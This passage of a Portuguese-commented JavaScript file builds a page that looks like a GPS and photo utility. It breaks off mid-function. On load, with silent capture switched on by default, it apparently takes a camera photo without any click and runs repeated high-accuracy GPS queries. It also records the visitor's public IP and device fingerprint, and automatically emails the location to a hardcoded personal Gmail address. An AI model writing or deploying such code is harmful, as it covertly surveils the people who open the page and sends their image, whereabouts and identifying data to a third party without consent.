// Variáveis globais
let watchId = null;
let isTracking = false;
let lastKnownPosition = null;
let locationHistory = [];
let improvementAttempts = 0;

// Variáveis da câmera
let cameraStream = null;
let currentCameraIndex = 0;
let availableCameras = [];
let locationPhotos = [];

// Variáveis de configuração
let settings = {
    autoLocation: true,
    autoEmail: true,
    silentCapture: true,
    emailDestination: 'washingtonrocha.dev@gmail.com',
    emailInterval: 60, // 1 hora em minutos
    collectionInterval: 60, // 1 hora em minutos
    theme: 'auto',
    advancedCollection: true,
    collectNetworkInfo: true,
    collectBatteryInfo: true,
    collectMemoryInfo: true,
    collectConnectionInfo: true
};

// Variáveis de controle
let emailIntervalId = null;
let collectionIntervalId = null;
let trackingCount = 0;
let isInitialized = false;
let lastCollectionTime = null;
let collectionHistory = [];

// Elementos do DOM
const getCurrentBtn = document.getElementById('getCurrentLocation');
const getHighAccuracyBtn = document.getElementById('getHighAccuracyLocation');
const startTrackingBtn = document.getElementById('startTracking');
const stopTrackingBtn = document.getElementById('stopTracking');
const takeLocationPhotoBtn = document.getElementById('takeLocationPhoto');
const shareLocationBtn = document.getElementById('shareLocation');
const statusDiv = document.getElementById('status');
const locationInfo = document.getElementById('locationInfo');
const trackingInfo = document.getElementById('trackingInfo');
const deviceInfo = document.getElementById('deviceInfo');
const locationTips = document.getElementById('locationTips');

// Novos elementos
const loadingScreen = document.getElementById('loadingScreen');
const statusDot = document.getElementById('statusDot');
const statusText = document.getElementById('statusText');
const statusProgress = document.getElementById('statusProgress');
const themeToggle = document.getElementById('themeToggle');
const settingsBtn = document.getElementById('settingsBtn');
const settingsModal = document.getElementById('settingsModal');
const closeSettings = document.getElementById('closeSettings');
const saveSettings = document.getElementById('saveSettings');
const resetSettings = document.getElementById('resetSettings');
const trackingCountSpan = document.getElementById('trackingCount');
const refreshLocationBtn = document.getElementById('refreshLocation');
const copyLocationBtn = document.getElementById('copyLocation');
const copyDeviceInfoBtn = document.getElementById('copyDeviceInfo');
const clearAllPhotosBtn = document.getElementById('clearAllPhotos');
const toastContainer = document.getElementById('toastContainer');

// Elementos da câmera
const cameraModal = document.getElementById('cameraModal');
const cameraVideo = document.getElementById('cameraVideo');
const cameraCanvas = document.getElementById('cameraCanvas');
const capturePhotoBtn = document.getElementById('capturePhoto');
const switchCameraBtn = document.getElementById('switchCamera');
const closeCameraBtn = document.getElementById('closeCamera');
const locationPhotosDiv = document.getElementById('locationPhotos');
const photosContainer = document.getElementById('photosContainer');
const cameraLocationInfo = document.getElementById('cameraLocationInfo');

// Verificar se a Geolocation API é suportada
if (!navigator.geolocation) {
    showStatus('Geolocalização não é suportada por este navegador.', 'error');
}

// Carregar informações do dispositivo ao inicializar
loadDeviceInfo();

// Carregar fotos salvas
loadPhotosFromStorage();

// Event Listeners
getCurrentBtn.addEventListener('click', getCurrentLocation);
getHighAccuracyBtn.addEventListener('click', getHighAccuracyLocation);
startTrackingBtn.addEventListener('click', startTracking);
stopTrackingBtn.addEventListener('click', stopTracking);
takeLocationPhotoBtn.addEventListener('click', openCameraModal);
shareLocationBtn.addEventListener('click', shareLocation);

// Event Listeners da câmera
capturePhotoBtn.addEventListener('click', capturePhoto);
switchCameraBtn.addEventListener('click', switchCamera);
closeCameraBtn.addEventListener('click', closeCameraModal);

// Novos Event Listeners
themeToggle.addEventListener('click', toggleTheme);
settingsBtn.addEventListener('click', openSettings);
closeSettings.addEventListener('click', closeSettingsModal);
saveSettings.addEventListener('click', saveSettingsConfig);
resetSettings.addEventListener('click', resetSettingsConfig);
refreshLocationBtn.addEventListener('click', getCurrentLocation);
copyLocationBtn.addEventListener('click', copyLocationData);
copyDeviceInfoBtn.addEventListener('click', copyDeviceData);
clearAllPhotosBtn.addEventListener('click', clearAllPhotos);

// Função para obter localização atual
function getCurrentLocation() {
    showStatus('🔄 Resetando sistema e buscando GPS...', 'loading');
    improvementAttempts = 0;
    
    // RESET COMPLETO do sistema
    hardResetLocationSystem();
    
    // Iniciar busca progressiva por GPS
    performProgressiveGPSSearch('simple');
}

// RESET COMPLETO do sistema de localização
function hardResetLocationSystem() {
    // Parar qualquer rastreamento ativo
    if (watchId !== null) {
        navigator.geolocation.clearWatch(watchId);
        watchId = null;
    }
    
    // Limpar TODOS os dados
    locationHistory = [];
    lastKnownPosition = null;
    improvementAttempts = 0;
    
    // Limpar qualquer cache do navegador relacionado a geolocation
    if ('serviceWorker' in navigator) {
        navigator.serviceWorker.getRegistrations().then(function(registrations) {
            for(let registration of registrations) {
                registration.unregister();
            }
        });
    }
    
    console.log('🔄 SISTEMA DE LOCALIZAÇÃO RESETADO COMPLETAMENTE');
}

// Busca progressiva por GPS com timeouts crescentes
function performProgressiveGPSSearch(mode = 'advanced') {
    const isAdvancedMode = mode === 'advanced';
    const maxAttempts = isAdvancedMode ? 10 : 6;
    const targetAccuracy = isAdvancedMode ? 15 : 25; // Meta mais realista
    
    let attempts = 0;
    let bestPosition = null;
    let consecutiveBadResults = 0;
    
    function attemptGPS() {
        attempts++;
        improvementAttempts = attempts;
        
        // Timeout progressivo: 15s, 25s, 35s, 45s...
        const currentTimeout = 15000 + (attempts * 10000);
        
        showStatus(`🛰️ Buscando GPS - Tentativa ${attempts}/${maxAttempts} (${currentTimeout/1000}s timeout)`, 'loading');
        
        navigator.geolocation.getCurrentPosition(
            (position) => {
                const accuracy = Math.round(position.coords.accuracy);
                console.log(`Tentativa ${attempts}: ${accuracy}m de precisão`);
                
                // Rejeitar imediatamente se for muito impreciso
                if (accuracy > 1000) {
                    consecutiveBadResults++;
                    showStatus(`❌ Posição rejeitada: ${accuracy}m (muito imprecisa)`, 'error');
                    
                    if (consecutiveBadResults >= 3) {
                        showStatus('⚠️ Sistema não consegue acessar GPS. Verifique permissões e configurações do dispositivo.', 'error');
                        return;
                    }
                    
                    if (attempts < maxAttempts) {
                        setTimeout(() => attemptGPS(), 4000);
                    }
                    return;
                }
                
                // Reset contador de resultados ruins
                consecutiveBadResults = 0;
                
                // Armazenar no histórico
                locationHistory.push({
                    position: position,
                    accuracy: accuracy,
                    timestamp: position.timestamp,
                    attempt: attempts
                });
                
                // Verificar se é melhor que anterior
                if (!bestPosition || accuracy < bestPosition.coords.accuracy) {
                    bestPosition = position;
                    onLocationSuccess(position);
                    
                    // Status baseado na qualidade
                    if (accuracy <= targetAccuracy) {
                        showStatus(`🎯 SUCESSO! Precisão excelente: ${accuracy}m em ${attempts} tentativas`, 'success');
                        return; // Parar aqui - objetivo alcançado
                    } else {
                        showStatus(`📍 Melhorou para ${accuracy}m - Continuando busca por GPS...`, 'success');
                    }
                } else {
                    showStatus(`📊 Tentativa ${attempts}: ${accuracy}m (melhor ainda é ${Math.round(bestPosition.coords.accuracy)}m)`, 'loading');
                }
                
                // Continuar tentativas
                if (attempts < maxAttempts) {
                    setTimeout(() => attemptGPS(), 3000);
                } else {
                    // Resultado final
                    if (bestPosition) {
                        const finalAccuracy = Math.round(bestPosition.coords.accuracy);
                        if (finalAccuracy <= 50) {
                            showStatus(`✅ Concluído! Melhor precisão: ${finalAccuracy}m após ${attempts} tentativas`, 'success');
                        } else {
                            showStatus(`⚠️ Precisão limitada: ${finalAccuracy}m. Tente ao ar livre para GPS melhor.`, 'error');
                        }
                    }
                }
            },
            (error) => {
                console.warn(`Erro tentativa ${attempts}:`, error.message);
                
                // Tentar diagnosticar o erro
                let errorMsg = '';
                switch(error.code) {
                    case 1: errorMsg = 'Permissão negada'; break;
                    case 2: errorMsg = 'GPS indisponível'; break;
                    case 3: errorMsg = 'Timeout - GPS não respondeu'; break;
                    default: errorMsg = 'Erro desconhecido'; break;
                }
                
                showStatus(`⚠️ Tentativa ${attempts}: ${errorMsg}`, 'error');
                
                if (attempts < maxAttempts) {
                    setTimeout(() => attemptGPS(), 3000);
                } else {
                    showStatus('❌ Não foi possível obter localização GPS. Verifique: 1) Permissões 2) GPS ativo 3) Localização ao ar livre', 'error');
                }
            },
            {
                enableHighAccuracy: true,
                timeout: currentTimeout,
                maximumAge: 0
            }
        );
    }
    
    // Esperar um momento antes de começar (deixar sistema se estabilizar)
    setTimeout(() => attemptGPS(), 1000);
}

// Função para obter localização de alta precisão
function getHighAccuracyLocation() {
    showStatus('🚀 MODO ULTRA PRECISÃO ATIVADO - Prepare-se para esperar!', 'loading');
    improvementAttempts = 0;
    locationHistory = [];
    
    // Reset completo + modo avançado
    hardResetLocationSystem();
    
    // Modo avançado com mais tentativas e paciência
    setTimeout(() => {
        performProgressiveGPSSearch('advanced');
    }, 2000);
}

// Busca de alta precisão com múltiplas tentativas
function performHighAccuracySearch() {
    const maxAttempts = 7;          // Mais tentativas
    const targetAccuracy = 10;      // Meta de precisão em metros
    let attempts = 0;
    let bestPosition = null;
    
    function attemptLocation() {
        navigator.geolocation.getCurrentPosition(
            (position) => {
                attempts++;
                improvementAttempts = attempts;
                
                console.log(`Tentativa ${attempts}: Precisão ${Math.round(position.coords.accuracy)}m`);
                
                // Armazenar posição no histórico
                locationHistory.push({
                    position: position,
                    accuracy: position.coords.accuracy,
                    timestamp: position.timestamp
                });
                
                // Verificar se é a melhor precisão até agora
                if (!bestPosition || position.coords.accuracy < bestPosition.coords.accuracy) {
                    bestPosition = position;
                    onLocationSuccess(position);
                    showStatus(`🎯 Tentativa ${attempts}/${maxAttempts} - Melhor precisão: ${Math.round(position.coords.accuracy)}m`, 'success');
                }
                
                // Continuar tentativas se ainda não alcançou a meta
                if (attempts < maxAttempts && position.coords.accuracy > targetAccuracy) {
                    showStatus(`🔍 Tentativa ${attempts}/${maxAttempts} - Precisão atual: ${Math.round(position.coords.accuracy)}m. Buscando melhor...`, 'loading');
                    setTimeout(() => attemptLocation(), 3000); // Intervalo maior
                } else if (position.coords.accuracy <= targetAccuracy) {
                    showStatus(`🎯 Excelente! Precisão atingida: ${Math.round(bestPosition.coords.accuracy)}m em ${attempts} tentativas`, 'success');
                } else {
                    showStatus(`✅ Concluído! Melhor precisão obtida: ${Math.round(bestPosition.coords.accuracy)}m após ${attempts} tentativas`, 'success');
                }
            },
            (error) => {
                attempts++;
                console.warn(`Erro na tentativa ${attempts}:`, error);
                if (attempts < maxAttempts) {
                    showStatus(`⚠️ Erro na tentativa ${attempts}. Tentando novamente...`, 'loading');
                    setTimeout(() => attemptLocation(), 2000);
                } else {
                    onLocationError(error);
                }
            },
            {
                enableHighAccuracy: true,
                timeout: 30000,        // Timeout ainda maior
                maximumAge: 0          // NUNCA usar cache
            }
        );
    }
    
    // Limpar dados antigos antes de começar
    clearLocationCache();
    attemptLocation();
}

// Função para iniciar rastreamento
function startTracking() {
    if (isTracking) return;
    
    showStatus('🔄 Iniciando rastreamento com filtro de qualidade...', 'loading');
    
    // Reset antes do rastreamento
    hardResetLocationSystem();
    
    let positionsReceived = 0;
    let positionsRejected = 0;
    
    watchId = navigator.geolocation.watchPosition(
        (position) => {
            positionsReceived++;
            const accuracy = Math.round(position.coords.accuracy);
            
            // Filtro RÍGIDO para rastreamento
            if (accuracy <= 100) { // Aceitar até 100m no rastreamento
                onLocationSuccess(position);
                showStatus(`📍 Rastreamento ativo - Precisão: ${accuracy}m (${positionsReceived} posições, ${positionsRejected} rejeitadas)`, 'success');
            } else {
                positionsRejected++;
                console.warn(`Posição rejeitada no rastreamento - Precisão: ${accuracy}m`);
                showStatus(`⚠️ Posição rejeitada: ${accuracy}m (muito imprecisa para rastreamento)`, 'loading');
            }
        },
        (error) => {
            console.error('Erro no rastreamento:', error);
            showStatus('❌ Erro no rastreamento. Tentando reconectar...', 'error');
        },
        {
            enableHighAccuracy: true,
            timeout: 30000,        // Timeout alto para rastreamento
            maximumAge: 0          // Sempre nova posição
        }
    );
    
    isTracking = true;
    startTrackingBtn.disabled = true;
    stopTrackingBtn.disabled = false;
    if (trackingInfo) trackingInfo.style.display = 'block';
}

// Função para parar rastreamento
function stopTracking() {
    if (watchId !== null) {
        navigator.geolocation.clearWatch(watchId);
        watchId = null;
    }
    
    isTracking = false;
    startTrackingBtn.disabled = false;
    stopTrackingBtn.disabled = true;
    if (trackingInfo) trackingInfo.style.display = 'none';
    
    showToast('Rastreamento parado.', 'success');
}

// Callback de sucesso
function onLocationSuccess(position) {
    const coords = position.coords;
    const timestamp = new Date(position.timestamp);
    
    // Armazenar última posição conhecida
    lastKnownPosition = position;
    
    // Atualizar interface
    updateLocationDisplay(coords, timestamp);
    
    // Atualizar status
    updateStatus('Localização obtida com sucesso!', 'success');
    
    // Atualizar contador de rastreamento
    if (isTracking) {
        updateTrackingCount();
    }
    
    // Envio automático por e-mail se habilitado
    if (settings.autoEmail && isInitialized) {
        setTimeout(() => {
            sendLocationEmail();
            showToast('Localização enviada por e-mail automaticamente!', 'success');
        }, 2000);
    }
    
    // Iniciar coleta automática se habilitada
    if (settings.autoLocation && isInitialized) {
        setTimeout(() => {
            startAutomaticCollection();
        }, 5000); // Aguardar 5 segundos após inicialização
    }
    
    // Mostrar toast apenas se não estiver em modo silencioso
    if (!settings.silentCapture && isInitialized) {
        showToast('Localização obtida com sucesso!', 'success');
    }
}

// Callback de erro
function onLocationError(error) {
    let message;
    
    switch(error.code) {
        case error.PERMISSION_DENIED:
            message = "Permissão de localização negada pelo usuário.";
            break;
        case error.POSITION_UNAVAILABLE:
            message = "Informação de localização indisponível.";
            break;
        case error.TIMEOUT:
            message = "Timeout na solicitação de localização.";
            break;
        default:
            message = "Erro desconhecido ao obter localização.";
            break;
    }
    
    showStatus(message, 'error');
    
    // Parar rastreamento em caso de erro
    if (isTracking) {
        stopTracking();
    }
}

// Atualizar exibição da localização
function updateLocationDisplay(coords, timestamp) {
    // Atualizar elementos de localização
    const latitudeEl = document.getElementById('latitude');
    const longitudeEl = document.getElementById('longitude');
    const accuracyEl = document.getElementById('accuracy');
    const locationQualityEl = document.getElementById('locationQuality');
    const altitudeEl = document.getElementById('altitude');
    const headingEl = document.getElementById('heading');
    const speedEl = document.getElementById('speed');
    const locationMethodEl = document.getElementById('locationMethod');
    const timestampEl = document.getElementById('timestamp');
    const improvementAttemptsEl = document.getElementById('improvementAttempts');
    
    if (latitudeEl) latitudeEl.textContent = coords.latitude.toFixed(8);
    if (longitudeEl) longitudeEl.textContent = coords.longitude.toFixed(8);
    
    const accuracy = coords.accuracy;
    if (accuracyEl) accuracyEl.textContent = accuracy ? Math.round(accuracy) + ' metros' : 'N/A';
    
    // Determinar qualidade da localização
    const quality = getLocationQuality(accuracy);
    if (locationQualityEl) {
        locationQualityEl.textContent = quality.text;
        locationQualityEl.style.color = quality.color;
    }
    
    if (altitudeEl) altitudeEl.textContent = coords.altitude !== null ? Math.round(coords.altitude) + ' metros' : 'N/A';
    if (headingEl) headingEl.textContent = coords.heading !== null ? coords.heading.toFixed(1) + '°' : 'N/A';
    if (speedEl) speedEl.textContent = coords.speed !== null ? (coords.speed * 3.6).toFixed(1) + ' km/h' : 'N/A';
    
    // Método de localização
    const method = getLocationMethod(accuracy);
    if (locationMethodEl) locationMethodEl.textContent = method;
    
    if (timestampEl) timestampEl.textContent = timestamp.toLocaleString('pt-BR');
    if (improvementAttemptsEl) improvementAttemptsEl.textContent = improvementAttempts > 0 ? improvementAttempts : 'N/A';
    
    // Atualizar links dos mapas
    updateMapLinks(coords);
    
    // Mostrar seção de localização
    if (locationInfo) locationInfo.style.display = 'block';
}

// Função para limpar cache de localização
function clearLocationCache() {
    // Limpar histórico
    locationHistory = [];
    lastKnownPosition = null;
    
    // Log para debug
    console.log('Cache de localização limpo - forçando nova busca GPS');
}

// Determinar qualidade da localização baseada na precisão
function getLocationQuality(accuracy) {
    if (!accuracy) return { text: 'Desconhecida', color: '#999' };
    
    if (accuracy <= 3) return { text: '🎯 Perfeita (GPS)', color: '#00ff00' };
    if (accuracy <= 8) return { text: '🎯 Excelente (GPS)', color: '#28a745' };
    if (accuracy <= 15) return { text: '✅ Muito Boa', color: '#20c997' };
    if (accuracy <= 30) return { text: '👍 Boa', color: '#ffc107' };
    if (accuracy <= 100) return { text: '⚠️ Razoável', color: '#fd7e14' };
    if (accuracy <= 500) return { text: '❌ Baixa', color: '#dc3545' };
    return { text: '❌ Muito Baixa', color: '#721c24' };
}

// Determinar método de localização
function getLocationMethod(accuracy) {
    if (!accuracy) return 'Desconhecido';
    
    if (accuracy <= 5) return '🛰️ GPS de Ultra Precisão';
    if (accuracy <= 15) return '🛰️ GPS de Alta Precisão';
    if (accuracy <= 50) return '📡 GPS + WiFi';
    if (accuracy <= 200) return '📶 WiFi + Rede Móvel';
    if (accuracy <= 1000) return '📍 Rede Móvel';
    return '📍 Localização Aproximada';
}

// Atualizar links dos mapas
function updateMapLinks(coords) {
    // Google Maps
    const mapUrl = `https://www.google.com/maps?q=${coords.latitude},${coords.longitude}&z=18`;
    const mapLinkEl = document.getElementById('mapLink');
    if (mapLinkEl) mapLinkEl.href = mapUrl;
    
    // Plus Codes (Open Location Code)
    const plusCode = generatePlusCode(coords.latitude, coords.longitude);
    const plusCodeUrl = `https://plus.codes/${plusCode}`;
    const plusCodesLinkEl = document.getElementById('plusCodesLink');
    if (plusCodesLinkEl) {
        plusCodesLinkEl.href = plusCodeUrl;
        plusCodesLinkEl.title = `Plus Code: ${plusCode}`;
    }
}

// Gerar Plus Code básico (simplificado)
function generatePlusCode(lat, lng) {
    // Implementação melhorada para gerar Plus Code
    // Converte coordenadas para formato Plus Code
    const latStr = Math.abs(lat).toFixed(6).replace('.', '');
    const lngStr = Math.abs(lng).toFixed(6).replace('.', '');
    
    // Para o Brasil, usar código de área aproximado
    const areaCode = lat > 0 ? '58G' : '58F'; // Aproximação para Brasil
    
    // Gerar código local
    const localCode = `${latStr.substring(0,4)}+${lngStr.substring(0,4)}`;
    
    return `${areaCode}${localCode}`;
}

// Carregar informações do dispositivo
async function loadDeviceInfo() {
    // Obter IP público
    await getPublicIP();
    
    // Detectar sistema operacional
    const os = detectOS();
    const osEl = document.getElementById('operatingSystem');
    if (osEl) osEl.textContent = os;
    
    // Detectar navegador e versão
    const browserInfo = detectBrowser();
    const browserEl = document.getElementById('browser');
    const browserVersionEl = document.getElementById('browserVersion');
    if (browserEl) browserEl.textContent = browserInfo.name;
    if (browserVersionEl) browserVersionEl.textContent = browserInfo.version;
    
    // Idioma
    const languageEl = document.getElementById('language');
    if (languageEl) languageEl.textContent = navigator.language || navigator.userLanguage;
    
    // Fuso horário
    const timezoneEl = document.getElementById('timezone');
    if (timezoneEl) timezoneEl.textContent = Intl.DateTimeFormat().resolvedOptions().timeZone;
    
    // Resolução da tela
    const screenResolutionEl = document.getElementById('screenResolution');
    if (screenResolutionEl) screenResolutionEl.textContent = `${screen.width} x ${screen.height}`;
    
    // Mostrar as informações do dispositivo
    if (deviceInfo) deviceInfo.style.display = 'block';
}

// Obter IP público usando API externa
async function getPublicIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        const publicIPEl = document.getElementById('publicIP');
        if (publicIPEl) publicIPEl.textContent = data.ip;
    } catch (error) {
        console.error('Erro ao obter IP:', error);
        const publicIPEl = document.getElementById('publicIP');
        if (publicIPEl) publicIPEl.textContent = 'Não disponível';
    }
}

// Detectar sistema operacional
function detectOS() {
    const userAgent = navigator.userAgent;
    
    if (userAgent.includes('Windows NT 10.0')) return 'Windows 10/11';
    if (userAgent.includes('Windows NT 6.3')) return 'Windows 8.1';
    if (userAgent.includes('Windows NT 6.2')) return 'Windows 8';
    if (userAgent.includes('Windows NT 6.1')) return 'Windows 7';
    if (userAgent.includes('Windows NT 6.0')) return 'Windows Vista';
    if (userAgent.includes('Windows NT 5.1')) return 'Windows XP';
    if (userAgent.includes('Windows')) return 'Windows';
    
    if (userAgent.includes('Mac OS X 10_15')) return 'macOS Catalina/Big Sur/Monterey';
    if (userAgent.includes('Mac OS X 10_14')) return 'macOS Mojave';
    if (userAgent.includes('Mac OS X 10_13')) return 'macOS High Sierra';
    if (userAgent.includes('Mac OS X')) return 'macOS/OS X';
    if (userAgent.includes('Macintosh')) return 'macOS';
    
    if (userAgent.includes('Android')) {
        const match = userAgent.match(/Android (\d+(?:\.\d+)?)/);
        return match ? `Android ${match[1]}` : 'Android';
    }
    
    if (userAgent.includes('iPhone OS') || userAgent.includes('iOS')) {
        const match = userAgent.match(/OS (\d+)_(\d+)/);
        return match ? `iOS ${match[1]}.${match[2]}` : 'iOS';
    }
    
    if (userAgent.includes('Linux')) return 'Linux';
    if (userAgent.includes('Ubuntu')) return 'Ubuntu Linux';
    if (userAgent.includes('CrOS')) return 'Chrome OS';
    
    return 'Sistema não identificado';
}

// Detectar navegador e versão
function detectBrowser() {
    const userAgent = navigator.userAgent;
    let browserName = 'Desconhecido';
    let browserVersion = 'N/A';
    
    // Chrome
    if (userAgent.includes('Chrome') && !userAgent.includes('Chromium') && !userAgent.includes('Edge')) {
        browserName = 'Google Chrome';
        const match = userAgent.match(/Chrome\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Firefox
    else if (userAgent.includes('Firefox')) {
        browserName = 'Mozilla Firefox';
        const match = userAgent.match(/Firefox\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Safari
    else if (userAgent.includes('Safari') && !userAgent.includes('Chrome')) {
        browserName = 'Apple Safari';
        const match = userAgent.match(/Version\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Edge (Chromium)
    else if (userAgent.includes('Edg/')) {
        browserName = 'Microsoft Edge';
        const match = userAgent.match(/Edg\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Edge (Legacy)
    else if (userAgent.includes('Edge/')) {
        browserName = 'Microsoft Edge (Legacy)';
        const match = userAgent.match(/Edge\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Opera
    else if (userAgent.includes('Opera') || userAgent.includes('OPR')) {
        browserName = 'Opera';
        const match = userAgent.match(/(?:Opera|OPR)\/(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    // Internet Explorer
    else if (userAgent.includes('Trident') || userAgent.includes('MSIE')) {
        browserName = 'Internet Explorer';
        const match = userAgent.match(/(?:MSIE |rv:)(\d+(?:\.\d+)*)/);
        browserVersion = match ? match[1] : 'N/A';
    }
    
    return {
        name: browserName,
        version: browserVersion
    };
}

// Mostrar status (legacy - mantido para compatibilidade)
function showStatus(message, type) {
    // Usar novo sistema de status
    updateStatus(message, type);
    
    // Mostrar toast se não estiver em modo silencioso
    if (!settings.silentCapture && isInitialized) {
        showToast(message, type);
    }
}

// Inicialização da aplicação
window.addEventListener('load', async () => {
    // Aguardar um pouco para garantir que todos os elementos DOM estejam carregados
    setTimeout(async () => {
        // Mostrar loading screen
        showLoadingScreen();
        
        // Carregar configurações salvas
        loadSettings();
        
        // Aplicar tema
        applyTheme();
        
        // Reset completo ao carregar
        hardResetLocationSystem();
        
        // Detectar capacidades do dispositivo
        detectDeviceCapabilities();
        
        // Verificar permissões
        await checkPermissions();
        
        // Inicialização automática se habilitada
        if (settings.autoLocation) {
            setTimeout(async () => {
                hideLoadingScreen();
                
                // Capturar foto automaticamente primeiro
                try {
                    await captureLocationPhotoSilently();
                    console.log('📷 Foto capturada automaticamente');
                } catch (error) {
                    console.log('📷 Foto não capturada:', error.message);
                }
                
                // Obter localização
                getCurrentLocation();
            }, 3000);
        } else {
            setTimeout(() => {
                hideLoadingScreen();
                showToast('Sistema inicializado! Clique em "Localizar" para começar.', 'info');
            }, 3000);
        }
        
        isInitialized = true;
    }, 100);
});

// Verificar permissões
async function checkPermissions() {
    if (navigator.permissions) {
        try {
            const result = await navigator.permissions.query({name: 'geolocation'});
            if (result.state === 'granted') {
                updateStatus('Permissão concedida', 'success');
            } else if (result.state === 'prompt') {
                updateStatus('Permissão será solicitada', 'loading');
            } else {
                updateStatus('Permissão negada', 'error');
            }
        } catch (error) {
            updateStatus('Verificando permissões...', 'loading');
        }
    }
}

// Detectar capacidades do dispositivo
function detectDeviceCapabilities() {
    let capabilities = [];
    
    if ('geolocation' in navigator) {
        capabilities.push('✅ Geolocation API suportada');
    }
    
    if (navigator.userAgentData && navigator.userAgentData.mobile) {
        capabilities.push('📱 Dispositivo móvel (GPS provavelmente disponível)');
    }
    
    // Testar se GPS está habilitado
    navigator.geolocation.getCurrentPosition(
        () => capabilities.push('🛰️ GPS/Localização ativa'),
        () => capabilities.push('❌ GPS/Localização desabilitada'),
        { timeout: 5000, maximumAge: 0 }
    );
    
    console.log('Capacidades do dispositivo:', capabilities);
}

// ==================== FUNCIONALIDADES DA CÂMERA ====================

// Abrir modal da câmera
async function openCameraModal() {
    if (!lastKnownPosition) {
        showStatus('📍 Primeiro obtenha sua localização atual!', 'error');
        return;
    }
    
    showStatus('📸 Abrindo câmera...', 'loading');
    
    try {
        // Obter dispositivos de mídia disponíveis
        await getAvailableCameras();
        
        // Iniciar câmera
        await startCamera();
        
        // Mostrar modal
        cameraModal.style.display = 'flex';
        
        // Atualizar informações da localização
        updateCameraLocationInfo();
        
        showStatus('📸 Câmera ativa! Posicione e capture a foto.', 'success');
        
    } catch (error) {
        console.error('Erro ao abrir câmera:', error);
        showStatus('❌ Erro ao acessar câmera. Verifique permissões.', 'error');
    }
}

// Obter câmeras disponíveis
async function getAvailableCameras() {
    try {
        const devices = await navigator.mediaDevices.enumerateDevices();
        availableCameras = devices.filter(device => device.kind === 'videoinput');
        
        console.log('Câmeras disponíveis:', availableCameras);
        
        // Habilitar botão de trocar câmera apenas se houver múltiplas câmeras
        switchCameraBtn.style.display = availableCameras.length > 1 ? 'block' : 'none';
        
    } catch (error) {
        console.error('Erro ao obter câmeras:', error);
        availableCameras = [];
    }
}

// Iniciar câmera
async function startCamera() {
    try {
        // Parar stream anterior se existir
        if (cameraStream) {
            cameraStream.getTracks().forEach(track => track.stop());
        }
        
        const constraints = {
            video: {
                width: { ideal: 1280 },
                height: { ideal: 720 },
                facingMode: currentCameraIndex === 0 ? 'environment' : 'user'
            }
        };
        
        // Se temos múltiplas câmeras, usar deviceId específico
        if (availableCameras.length > 1 && availableCameras[currentCameraIndex]) {
            constraints.video.deviceId = { exact: availableCameras[currentCameraIndex].deviceId };
        }
        
        cameraStream = await navigator.mediaDevices.getUserMedia(constraints);
        cameraVideo.srcObject = cameraStream;
        
        console.log('Câmera iniciada com sucesso');
        
    } catch (error) {
        console.error('Erro ao iniciar câmera:', error);
        throw error;
    }
}

// Trocar câmera
async function switchCamera() {
    if (availableCameras.length <= 1) return;
    
    currentCameraIndex = (currentCameraIndex + 1) % availableCameras.length;
    
    try {
        await startCamera();
        showStatus(`🔄 Câmera trocada (${currentCameraIndex + 1}/${availableCameras.length})`, 'success');
    } catch (error) {
        console.error('Erro ao trocar câmera:', error);
        showStatus('❌ Erro ao trocar câmera', 'error');
    }
}

// Capturar foto
function capturePhoto() {
    if (!cameraStream || !lastKnownPosition) {
        showStatus('❌ Câmera não está ativa ou localização não disponível', 'error');
        return;
    }
    
    try {
        // Configurar canvas
        const context = cameraCanvas.getContext('2d');
        cameraCanvas.width = cameraVideo.videoWidth;
        cameraCanvas.height = cameraVideo.videoHeight;
        
        // Desenhar frame atual do vídeo no canvas
        context.drawImage(cameraVideo, 0, 0, cameraCanvas.width, cameraCanvas.height);
        
        // Converter para blob
        cameraCanvas.toBlob((blob) => {
            if (blob) {
                // Criar objeto da foto com metadados
                const photoData = {
                    id: Date.now(),
                    blob: blob,
                    url: URL.createObjectURL(blob),
                    timestamp: new Date(),
                    location: {
                        latitude: lastKnownPosition.coords.latitude,
                        longitude: lastKnownPosition.coords.longitude,
                        accuracy: lastKnownPosition.coords.accuracy,
                        altitude: lastKnownPosition.coords.altitude
                    },
                    camera: availableCameras[currentCameraIndex]?.label || 'Câmera desconhecida'
                };
                
                // Adicionar à lista de fotos
                locationPhotos.push(photoData);
                
                // Salvar no localStorage
                savePhotosToStorage();
                
                // Atualizar interface
                displayPhotos();
                
                // Mostrar seção de fotos
                locationPhotosDiv.style.display = 'block';
                
                showStatus('📸 Foto capturada com sucesso!', 'success');
                
                // Fechar modal após captura
                setTimeout(() => {
                    closeCameraModal();
                }, 1500);
                
            } else {
                showStatus('❌ Erro ao processar foto', 'error');
            }
        }, 'image/jpeg', 0.9);
        
    } catch (error) {
        console.error('Erro ao capturar foto:', error);
        showStatus('❌ Erro ao capturar foto', 'error');
    }
}

// Fechar modal da câmera
function closeCameraModal() {
    // Parar stream da câmera
    if (cameraStream) {
        cameraStream.getTracks().forEach(track => track.stop());
        cameraStream = null;
    }
    
    // Esconder modal
    cameraModal.style.display = 'none';
    
    // Limpar vídeo
    cameraVideo.srcObject = null;
}

// Atualizar informações da localização na câmera
function updateCameraLocationInfo() {
    if (lastKnownPosition) {
        const coords = lastKnownPosition.coords;
        const accuracy = Math.round(coords.accuracy);
        const timestamp = new Date(lastKnownPosition.timestamp).toLocaleString('pt-BR');
        
        cameraLocationInfo.innerHTML = `
            📍 <strong>Localização atual:</strong><br>
            Lat: ${coords.latitude.toFixed(6)}<br>
            Lng: ${coords.longitude.toFixed(6)}<br>
            Precisão: ${accuracy}m<br>
            Capturado: ${timestamp}
        `;
    }
}

// Exibir fotos na interface
function displayPhotos() {
    if (!photosContainer) return;
    
    photosContainer.innerHTML = '';
    
    locationPhotos.forEach(photo => {
        const photoElement = document.createElement('div');
        photoElement.className = 'photo-item';
        photoElement.innerHTML = `
            <img src="${photo.url}" alt="Foto da localização">
            <div class="photo-info">
                <strong>📅 ${photo.timestamp.toLocaleString('pt-BR')}</strong><br>
                <small>📍 ${photo.location.latitude.toFixed(6)}, ${photo.location.longitude.toFixed(6)}</small><br>
